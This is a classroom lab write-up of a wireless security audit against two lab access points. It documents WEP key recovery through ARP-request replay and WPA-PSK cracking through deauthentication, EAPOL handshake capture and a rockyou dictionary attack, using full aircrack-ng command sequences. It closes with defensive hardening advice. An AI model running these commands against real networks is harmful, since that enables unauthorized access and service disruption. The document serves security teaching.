# 02 - Authorized WEP & WPA/WPA2-PSK Wireless Security Auditing

| Field | Details |
| :--- | :--- |
| **Authors** | Jahaziel Manuel Mateo Perez & Danielea Lindsay |
| **Environment** | Isolated Classroom Wireless Lab (VMware Workstation `KaliNet` VM) |
| **Hardware & Software** | ALFA Network USB Wireless Adapter (Realtek `RTL8812AU`), Kali Linux (`6.19.14+kali-amd64`), Aircrack-ng Suite (`1.7`), `rockyou.txt` |
| **Authorized Lab Targets** | `ByteBrew-Guest` (WEP, Ch 6, `C0:56:27:1F:6C:59`) & `ByteBrew-Admin` (WPA/TKIP/PSK, Ch 6, `C0:56:27:1E:77:2A`) |

> **Authorization & Ethical Scope Notice:** All packet captures, ARP replays, deauthentication frames, and key-recovery steps documented below were conducted strictly inside an authorized classroom lab against dedicated instructional access points (`ByteBrew-Guest` and `ByteBrew-Admin`). Never run monitor-mode injection or key-recovery tools against networks without explicit written authorization.

---

## Executive Summary

This technical guide demonstrates why legacy wireless protocols (**WEP** and **WPA/WPA2-PSK** with weak passphrases or deprecated **TKIP**) fail against modern attacks, and translates those findings into actionable Blue Team hardening controls:
* **WEP (`ByteBrew-Guest`):** Exploits RC4's 24-bit plaintext Initialization Vector (IV) weakness via ARP-request replay to collect `483,479 IVs` and mathematically recover the key (`DE:FE:C8:ED:01`) with 100% accuracy.
* **WPA/WPA2-PSK (`ByteBrew-Admin`):** Captures a 4-way **EAPOL** handshake triggered by controlled deauthentication frames and performs offline dictionary testing with `rockyou.txt`, recovering the weak pre-shared key (`chunkymonkey`) in 5 seconds.

---

## Phase 1: Lab Environment & ALFA Adapter Preparation

### 1. Confirming Kali VM & USB Adapter Passthrough

Because virtualized VMware NICs do not expose native 802.11 monitor mode or raw frame injection, an external **ALFA USB Wireless Adapter** (Realtek `RTL8812AU`) was passed directly from the host into the `KaliNet` VM via **VM -> Removable Devices -> Realtek 802.11n NIC -> Connect (Disconnect from Host)**.

![KaliNet VM confirming user and kernel version via whoami and uname -a](images/01-kali-vm-uname-verification.png)

![VMware Workstation menu passing Realtek 802.11n USB NIC through to KaliNet](images/02-vmware-usb-adapter-passthrough.png)

### 2. Verifying USB Recognition, Interface Capabilities & Wordlist

Confirmed driver attachment (`lsusb`), wireless interface name (`iw dev` -> `wlan0` in `managed` mode), link state (`ip link`), zero soft/hard radio blocks (`rfkill list`), supported ciphers/monitor mode (`iw list`), and the presence of `/usr/share/wordlists/rockyou.txt.gz`.

```bash
lsusb
iw dev
ip link
rfkill list
iw list
ls -lh /usr/share/wordlists/
```

![lsusb confirming Realtek RTL8812AU 802.11a/b/g/n/ac WLAN adapter detection](images/03-lsusb-realtek-rtl8812au.png)

![iw dev showing wlan0 in managed mode](images/04-iw-dev-wlan0-managed.png)

![ip link showing wlan0 state and permanent MAC address 00:c0:ca:ab:46:37](images/05-ip-link-wlan0-state.png)

![rfkill list confirming no soft or hard wireless radio blocks](images/06-rfkill-list-unblocked.png)

![iw list confirming monitor mode and WEP/TKIP/CCMP cipher support](images/07-iw-list-monitor-ciphers.png)

![Listing /usr/share/wordlists/ confirming rockyou.txt.gz availability](images/08-rockyou-wordlist-check.png)

---

## Phase 2: Wireless Discovery & Target Identification

Scanning the surrounding 2.4 GHz spectrum with `sudo airodump-ng wlan0` isolated the two dedicated classroom targets on **Channel 6**:

| Target ESSID | BSSID | Channel | ENC / CIPHER / AUTH | Security Assessment |
| :--- | :--- | :---: | :--- | :--- |
| **`ByteBrew-Guest`** | `C0:56:27:1F:6C:59` | 6 | `WEP` / `WEP` / `OPN` | Vulnerable to statistical IV recovery regardless of key length |
| **`ByteBrew-Admin`** | `C0:56:27:1E:77:2A` | 6 | `WPA` / `TKIP` / `PSK` | Uses deprecated TKIP (RC4-based) and susceptible to offline EAPOL PSK cracking |

![airodump-ng discovery highlighting ByteBrew-Admin and ByteBrew-Guest on Channel 6](images/09-airodump-target-discovery.png)

---

## Phase 3: WEP Key Recovery (`ByteBrew-Guest`)

### 1. Enabling Monitor Mode

Stopped conflicting background processes (`wpa_supplicant`) and enabled monitor mode on `wlan0`:

```bash
sudo airmon-ng check kill
sudo airmon-ng start wlan0
```

![airmon-ng check kill and enabling monitor mode on wlan0](images/10-airmon-ng-monitor-mode.png)

### 2. Capturing IVs & Accelerating Traffic via ARP-Request Replay

Pinned `airodump-ng` to Channel 6 and `ByteBrew-Guest`'s BSSID while using `aireplay-ng` ARP-request replay (`-3`) to stimulate rapid IV generation (~485 to 500 packets/sec):

```bash
sudo airodump-ng -c 6 --bssid C0:56:27:1F:6C:59 -w wep_capture wlan0
sudo aireplay-ng -3 -b C0:56:27:1F:6C:59 -h 00:c0:ca:ab:46:37 wlan0
```

> **Lab Troubleshooting Lesson:** Initial replay attempts returned `0 ARP requests` and `got a deauth/disassoc packet. Is the source MAC associated?` until the correct associated client/source MAC address was verified.

![aireplay-ng mode -3 ARP request replay generating 485 to 500 packets per second](images/11-aireplay-ng-wep-arp-replay.png)

### 3. Cracking the WEP Key & Verifying Live Connectivity

Once `wep_capture-02.cap` accumulated **487,491 data frames** (`483,479 IVs`), `aircrack-ng` mathematically recovered the key instantaneously:

```bash
aircrack-ng -K -b C0:56:27:1F:6C:59 wep_capture-02.cap
# KEY FOUND! [ DE:FE:C8:ED:01 ]
# Decrypted correctly: 100%
```

![airodump-ng capture alongside aircrack-ng recovering WEP key DE:FE:C8:ED:01](images/12-aircrack-ng-wep-key-found.png)

Restoring `wlan0` back to managed mode (`udevadm trigger && udevadm settle`) and connecting with `nmcli` confirmed full connectivity (`ping 8.8.8.8` succeeded with 0% loss and `www.google.com` loaded):

```bash
sudo nmcli device wifi connect "ByteBrew-Guest" password DEFEC8ED01
nmcli device status
ping 8.8.8.8
```

![Verifying recovered WEP key via nmcli connection, ping 8.8.8.8, and Google web page](images/13-wep-connection-ping-verified.png)

---

## Phase 4: WPA/WPA2-PSK Handshake Capture & Recovery (`ByteBrew-Admin`)

Unlike WEP, WPA-PSK cannot be cracked via IV collection. Recovery requires capturing a client's **4-way EAPOL authentication handshake** and testing candidate passphrases offline.

### 1. Re-enabling Monitor Mode & Locking to Channel 6

```bash
sudo airmon-ng check kill
sudo airmon-ng stop wlan0
sudo airmon-ng start wlan0 6
iwconfig
```

![Stopping wpa_supplicant and verifying wlan0 monitor mode via iwconfig](images/14-wpa-airmon-ng-prep.png)

![airodump-ng confirming ByteBrew-Admin BSSID C0:56:27:1E:77:2A on Channel 6](images/15-wpa-target-bytebrew-admin.png)

![Locking monitor mode onto Channel 6 at 2.437 GHz](images/16-wpa-monitor-channel-6.png)

### 2. Targeted Capture & Deauthentication Troubleshooting

Started targeted capture on `ByteBrew-Admin` (`bytebrew_capture`). An initial directed deauthentication (`-0 5 -c 00:C0:CA:AB:46:37`) returned `0 ACKs` because that MAC was not an actively associated client. Sending a bounded broadcast deauthentication (`-0 10`) prompted active station `E4:A7:A0:9A:78:1F` to re-authenticate, triggering **`WPA handshake: C0:56:27:1E:77:2A`** in `airodump-ng`:

```bash
sudo airodump-ng -c 6 --bssid C0:56:27:1E:77:2A -w bytebrew_capture wlan0
sudo aireplay-ng -0 10 -a C0:56:27:1E:77:2A wlan0
```

![Initial directed deauthentication attempt reporting 0 ACKs alongside airodump-ng](images/17-wpa-directed-deauth-attempt.png)

![Broadcast deauthentication capturing WPA EAPOL handshake for ByteBrew-Admin](images/18-wpa-handshake-captured.png)

### 3. Validating Handshake & Cracking with `rockyou.txt`

Validated that `bytebrew_capture-05.cap` contained a complete handshake (`WPA (1 handshake)`), then ran an offline dictionary attack against `/usr/share/wordlists/rockyou.txt`:

```bash
sudo aircrack-ng bytebrew_capture-05.cap
sudo aircrack-ng -w /usr/share/wordlists/rockyou.txt -b C0:56:27:1E:77:2A bytebrew_capture-05.cap
```

* **Speed & Depth:** Tested `31,211` of `14,344,392` keys in **5 seconds** (`6,723.30 k/s`).
* **Recovered Passphrase:** **`chunkymonkey`**

![aircrack-ng validating 1 complete WPA handshake inside bytebrew_capture-05.cap](images/19-wpa-handshake-validation.png)

![aircrack-ng recovering WPA passphrase chunkymonkey using rockyou.txt in 5 seconds](images/20-wpa-rockyou-key-found.png)

### 4. Connection Verification

Disconnecting from `ByteBrew-Guest` and authenticating to **`ByteBrew-Admin`** with `chunkymonkey` confirmed successful access.

![Kali Linux Network Manager connected to ByteBrew-Admin using recovered key](images/21-wpa-bytebrew-admin-connected.png)

---

## Blue Team Hardening Recommendations

1. **Eliminate WEP and TKIP Immediately:** Increasing WEP key length does not fix its flawed 24-bit IV and RC4 design, and TKIP is deprecated. Migrate to **WPA3-SAE** or **WPA2-AES (CCMP)** with **802.11w Protected Management Frames (PMF)** to block spoofed deauthentication frames.
2. **Adopt Enterprise Authentication (`802.1X / RADIUS`):** Replace shared passphrases on administrative networks with per-user or certificate-based **WPA2/WPA3-Enterprise** so a single handshake capture cannot expose a shared credential.
3. **Enforce High-Entropy Passphrases (Where PSK Is Required):** Use long, random, non-dictionary passphrases (16+ characters) that resist offline `rockyou.txt` and GPU rule-based cracking.
4. **Segment Guest & Admin VLANs:** Isolate guest wireless networks at Layer 2/3 from internal administrative systems and monitor wireless intrusion detection systems (WIDS) for anomalous bursts of 802.11 deauthentication frames.
